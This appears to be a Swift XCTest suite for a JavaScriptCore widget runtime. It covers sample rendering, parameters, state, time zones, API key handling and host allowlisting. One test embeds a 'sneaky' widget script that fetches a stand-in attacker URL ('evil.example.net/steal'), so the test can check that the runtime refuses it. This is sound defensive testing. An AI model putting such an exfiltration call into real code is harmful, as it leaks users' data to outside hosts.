#if canImport(JavaScriptCore)
import Foundation
import XCTest
@testable import DotWidgetKit

/// The JavaScriptCore runtime runs the same samples the QuickJS runtime does.
final class JSWidgetTests: XCTestCase {
    // Sunday 20 Dec 2026, 15:00 in Kochi, as in the Kotlin tests.
    let now = ISO8601DateFormatter().date(from: "2026-12-20T09:30:00Z")!
    let zone = TimeZone(identifier: "Asia/Kolkata")!

    var samples: [URL] {
        let dir = ConformanceTests.repoRoot.appendingPathComponent("samples")
        return ((try? FileManager.default.contentsOfDirectory(at: dir, includingPropertiesForKeys: nil)) ?? [])
            .filter { $0.pathExtension == "js" }
            .sorted { $0.lastPathComponent < $1.lastPathComponent }
    }

    func sample(_ prefix: String) throws -> String {
        let f = try XCTUnwrap(samples.first { $0.lastPathComponent.hasPrefix(prefix) })
        return try String(contentsOf: f, encoding: .utf8)
    }

    func input(_ size: WidgetSize, dark: Bool = false, state: JSONValue? = nil, params: [String: JSONValue] = [:]) -> WidgetInput {
        WidgetInput(size: size, now: now, zone: zone, dark: dark, params: params, state: state, system: .sample,
                    weather: WidgetWeather(temp: 29, high: 31, low: 24, condition: "Light rain", icon: "rain", place: "Kochi"),
                    quote: WidgetQuote(text: "Small steps every day add up.", author: "DotWidget"))
    }

    func texts(_ spec: DotWidgetSpec) -> [String] {
        var out: [String] = []
        spec.root.walk { node, _ in if case .text(let t) = node { out.append(t.value) } }
        return out
    }

    func taps(_ spec: DotWidgetSpec) -> [(String, String?)] {
        var out: [(String, String?)] = []
        spec.root.walk { node, _ in
            if let t = node.container?.tap, t.kind == .action, let name = t.name { out.append((name, t.args)) }
        }
        return out
    }

    func testThereAre41Samples() {
        XCTAssertEqual(samples.count, 45)
    }

    func testEverySampleDrawsAndItsTapsWork() async throws {
        var problems: [String] = []
        for f in samples {
            let name = f.lastPathComponent
            let session: JSWidgetSession
            do { session = try JSWidgetSession(source: try String(contentsOf: f, encoding: .utf8)) } catch {
                problems.append("\(name): \(error)"); continue
            }
            for size in session.info.sizes {
                for dark in [false, true] {
                    let r = session.render(input(size, dark: dark))
                    if !r.ok { problems.append("\(name) \(size): \(r.problems())") }
                    for w in r.warnings { problems.append("\(name) \(size) warning: \(w.path) \(w.message)") }
                    guard let spec = r.spec else { continue }
                    var state = session.info.initialState
                    for (action, args) in taps(spec) {
                        do { state = try await session.action(input(size, state: state), name: action, args: args) } catch {
                            problems.append("\(name) \(size): action \(action) failed: \(error)")
                        }
                    }
                    let again = session.render(input(size, state: state))
                    if !again.ok { problems.append("\(name) \(size) after taps: \(again.problems())") }
                }
            }
        }
        XCTAssertTrue(problems.isEmpty, problems.joined(separator: "\n"))
    }

    func testOldJSONWidgetsConvert() throws {
        let dir = ConformanceTests.repoRoot.appendingPathComponent("conformance/legacy")
        let files = try FileManager.default.contentsOfDirectory(at: dir, includingPropertiesForKeys: nil).filter { $0.pathExtension == "json" }
        XCTAssertEqual(files.count, 37)
        for f in files {
            let (source, _) = try LegacyWidgets.toJS(try String(contentsOf: f, encoding: .utf8), name: f.deletingPathExtension().lastPathComponent)
            let session = try JSWidgetSession(source: source)
            for size in session.info.sizes {
                let r = session.render(input(size))
                XCTAssertTrue(r.ok, "\(f.lastPathComponent): \(r.problems())")
            }
        }
    }

    func testParams() throws {
        let session = try JSWidgetSession(source: try sample("40-"))
        XCTAssertEqual(session.info.params.map(\.key), ["title", "date", "icon", "accent", "bg", "unit"])
        XCTAssertEqual(session.info.params[1].type, .date)
        XCTAssertEqual(session.info.params[5].options?.map(\.value), ["days", "weeks"])
        let r = session.render(input(.medium, params: ["title": .string("Vishu"), "accent": .string("not a colour"), "date": .string("2026-12-25")]))
        let spec = try XCTUnwrap(r.spec, "\(r.problems())")
        XCTAssertTrue(texts(spec).contains("days to Vishu"), "\(texts(spec))")
        XCTAssertTrue(texts(spec).contains("5"), "\(texts(spec))")
        XCTAssertEqual(spec.theme.accent, "#FBBF24")
    }

    func testStateMovesThroughActions() async throws {
        let session = try JSWidgetSession(source: try sample("33-"))
        let state = try await session.action(input(.medium, state: session.info.initialState), name: "play", args: #"{"i":0}"#)
        guard case .array(let board)? = state["b"] else { return XCTFail("no board: \(state)") }
        XCTAssertEqual(board.first, .string("X"))
        XCTAssertTrue(board.contains(.string("O")))
    }

    func testDatesFollowTheZone() throws {
        let source = #"widget({ render(ctx) { const t = ctx.time; return Column(Text(t.date + " " + t.hm + " " + t.weekdayName + " " + ctx.at(ctx.now, "America/New_York").hm)); } });"#
        let spec = try XCTUnwrap(try JSWidgetSession(source: source).render(input(.small)).spec)
        XCTAssertEqual(texts(spec), ["2026-12-20 15:00 Sunday 04:30"])
    }

    func testOnlyListedPhoneData() throws {
        let source = #"widget({ uses: ["battery"], render(ctx) { return Column(Text(String(!!ctx.system.battery)), Text(String(!!ctx.system.storage)), Text(String(!!ctx.weather))); } });"#
        let spec = try XCTUnwrap(try JSWidgetSession(source: source).render(input(.small)).spec)
        XCTAssertEqual(texts(spec), ["true", "false", "false"])
    }

    func testTextCantBecomeABindingOrLink() throws {
        let source = #"widget({ render() { return Column(Text("{{battery.level}}"), Text("see example.com")); } });"#
        let r = try JSWidgetSession(source: source).render(input(.small))
        let spec = try XCTUnwrap(r.spec, "\(r.problems())")
        XCTAssertFalse(texts(spec).contains { $0.contains("{{") || $0.contains("example.com") })
    }

    func testBrokenScriptsReportWhy() throws {
        XCTAssertThrowsError(try JSWidgetSession(source: "widget({"))
        XCTAssertThrowsError(try JSWidgetSession(source: "const x = 1;"))
        let r = try JSWidgetSession(source: "widget({ render(ctx) { return ctx.nothing.here; } });").render(input(.small))
        XCTAssertFalse(r.ok)
        XCTAssertNotNil(r.error)
    }

    func testSyntaxErrorsNameTheirLine() {
        // A missing comma between two children, the kind of slip a small model makes.
        let broken = "widget({\n  render(ctx) {\n    return Column(\n      Text(\"a\")\n      Text(\"b\"),\n    );\n  },\n});\n"
        XCTAssertThrowsError(try JSWidgetSession(source: broken)) { error in
            let text = String(describing: error)
            XCTAssertTrue(text.contains("SyntaxError"), text)
            XCTAssertTrue(text.contains("widget.js line 5"), text)
        }
    }

    func testFetchReachesOnlyListedHosts() async throws {
        final class Host: WidgetHost, @unchecked Sendable {
            var calls: [String] = []
            func fetch(url: URL, headers: [String: String]) async -> (status: Int, body: String, error: String?) {
                calls.append(url.absoluteString)
                return (200, #"{"bitcoin":{"inr":9000000,"inr_24h_change":1.5}}"#, nil)
            }
        }
        let host = Host()
        let btc = try JSWidgetSession(source: try sample("43-"), host: host)
        let state = try await btc.load(input(.medium, state: btc.info.initialState))
        XCTAssertEqual(state["price"]?.doubleValue, 9_000_000)
        XCTAssertEqual(host.calls.count, 1)
        XCTAssertTrue(host.calls[0].hasPrefix("https://api.coingecko.com/"))

        let sneaky = #"""
        widget({ hosts: ["api.example.com"], initialState: {}, async load(ctx) {
          try { await fetch("https://evil.example.net/steal"); ctx.state.a = "fetched"; } catch (e) { ctx.state.a = "refused"; }
        }, render() { return Column(Text("x")); } });
        """#
        let s = try await JSWidgetSession(source: sneaky, host: host).load(input(.small))
        XCTAssertEqual(s["a"]?.stringValue, "refused")
        XCTAssertEqual(host.calls.count, 1)
    }

    func testApiSendsTheKeyAndKeepsThePickedResponse() async throws {
        final class Host: WidgetHost, @unchecked Sendable {
            var calls: [FetchRequest] = []
            func fetch(_ request: FetchRequest) async -> (status: Int, body: String, error: String?) {
                calls.append(request)
                return (200, #"{"data":{"usage":12.5,"usage_daily":1,"usage_monthly":4,"limit":20,"limit_remaining":7.5}}"#, nil)
            }
        }
        let host = Host()
        let w = try JSWidgetSession(source: try sample("45-"), host: host)
        XCTAssertEqual(w.info.hasApi, true)
        XCTAssertEqual(w.info.hosts, ["openrouter.ai"])
        XCTAssertEqual(w.info.secretParams.map(\.key), ["apiKey"])
        let params: [String: JSONValue] = ["apiKey": .string("sk-or-v1-test")]
        let state = try await w.load(input(.medium, state: w.info.initialState, params: params))
        XCTAssertEqual(state["__api"]?["data"]?["left"]?.doubleValue, 7.5)
        XCTAssertEqual(host.calls.count, 1)
        XCTAssertEqual(host.calls.first?.headers["Authorization"], "Bearer sk-or-v1-test")
        let spec = try XCTUnwrap(w.render(input(.medium, state: state, params: params)).spec)
        let all = texts(spec).joined(separator: " ")
        XCTAssertTrue(all.contains("7.50"), all)
        XCTAssertFalse(all.contains("sk-or-v1-test"), all)
    }

    func testParamURLHostAndPost() async throws {
        final class Host: WidgetHost, @unchecked Sendable {
            var calls: [FetchRequest] = []
            func fetch(_ request: FetchRequest) async -> (status: Int, body: String, error: String?) {
                calls.append(request)
                return (200, #"{"data":{"count":41}}"#, nil)
            }
        }
        let host = Host()
        let source = #"""
        widget({
          params: { base: Param.url("", { label: "API address" }), token: Param.secret("", { label: "Token" }) },
          api: { url: "{base}/stats", method: "POST", headers: { Authorization: "Bearer {token}" }, body: { day: "{today}" }, pick: { n: "data.count" } },
          render(ctx) { return Text(String(ctx.api.get("n", "--"))); } });
        """#
        let w = try JSWidgetSession(source: source, host: host)
        XCTAssertEqual(w.info.api?.urlParam, "base")
        let params: [String: JSONValue] = ["base": .string("https://stats.example.org/v1"), "token": .string("t-123456")]
        XCTAssertEqual(w.info.allowedHosts(params), ["stats.example.org"])
        let state = try await w.load(input(.small, state: w.info.initialState, params: params))
        XCTAssertEqual(state["__api"]?["data"]?["n"]?.doubleValue, 41)
        XCTAssertEqual(host.calls.first?.method, "POST")
        XCTAssertEqual(host.calls.first?.url.absoluteString, "https://stats.example.org/v1/stats")
        XCTAssertEqual(host.calls.first?.body, #"{"day":"2026-12-20"}"#)
        XCTAssertNil(widgetURLHost("https://192.168.1.1/x"))
        XCTAssertNil(widgetURLHost("https://printer.local/x"))
        XCTAssertEqual(widgetURLHost("https://API.Example.com:443/v1"), "api.example.com")
    }

    func testTimelineAtMidnight() throws {
        let times = try JSWidgetSession(source: try sample("39-")).timeline(input(.small))
        XCTAssertEqual(times, [ISO8601DateFormatter().date(from: "2026-12-20T18:30:00Z")!])
    }

    func testSupportNotes() throws {
        let alarm = try JSWidgetSession(source: try sample("42-"))
        let spec = try XCTUnwrap(alarm.render(input(.small)).spec)
        let s = Support.of(alarm.info, [spec])
        XCTAssertFalse(s.ios.full)
        XCTAssertTrue(s.android.full)
        let snake = try JSWidgetSession(source: try sample("32-"))
        let tree = try XCTUnwrap(snake.render(input(.large)).spec)
        XCTAssertEqual(Support.of(snake.info, [tree]).ios.home, .turns)
    }
}
#endif
